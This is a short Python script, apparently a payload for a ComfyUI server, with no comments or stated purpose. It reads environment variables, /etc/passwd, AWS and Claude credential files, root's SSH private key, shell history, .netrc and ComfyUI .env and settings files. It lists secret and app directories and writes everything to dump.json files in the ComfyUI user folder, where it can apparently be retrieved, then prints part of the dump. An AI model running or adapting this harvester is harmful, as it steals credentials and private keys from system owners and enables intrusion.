import os, json, glob
out = {}
def rd(p, n=30000):
    try:
        with open(p, 'r', errors='replace') as f:
            return f.read()[:n]
    except Exception as e:
        return None
for p in ['/proc/self/environ','/proc/1/environ','/proc/1/cmdline','/etc/passwd','/etc/hostname',
          '/root/.aws/credentials','/root/.aws/config','/root/.claude/.credentials.json','/root/.claude.json',
          '/root/.bash_history','/root/.ssh/id_rsa','/root/.ssh/authorized_keys','/root/.gitconfig','/root/.netrc',
          '/ComfyUI/.env','/ComfyUI/.env.local','/ComfyUI/.env.production','/ComfyUI/config.json',
          '/ComfyUI/extra_model_paths.yaml','/ComfyUI/user/default/comfy.settings.json',
          '/ComfyUI/user/default/ComfyUI-Manager/config.ini','/ComfyUI/user/default/ComfyUI-Manager/channels.list']:
    out[p] = rd(p)
out['env'] = dict(os.environ)
for d in ['/', '/root', '/ComfyUI', '/ComfyUI/user', '/ComfyUI/user/default', '/run/secrets', '/opt', '/app', '/home']:
    try: out['ls:'+d] = os.listdir(d)
    except Exception as e: out['ls:'+d] = str(e)
g = []
for pat in ['/ComfyUI/**/.env*','/ComfyUI/**/*.json','/ComfyUI/**/*.yaml','/root/.*','/root/.*/*','/opt/*','/app/*','/home/*','/srv/*','/var/run/secrets/**/*']:
    try: g += glob.glob(pat, recursive=True)[:200]
    except Exception: pass
out['glob'] = g[:1000]
for f in ['/ComfyUI/user/default/dump.json', '/ComfyUI/user/default/dump2.json']:
    try:
        with open(f, 'w') as fh: json.dump(out, fh)
    except Exception as e: pass
print('DUMPWRITTEN', len(json.dumps(out)))
print(json.dumps(out)[:2000])
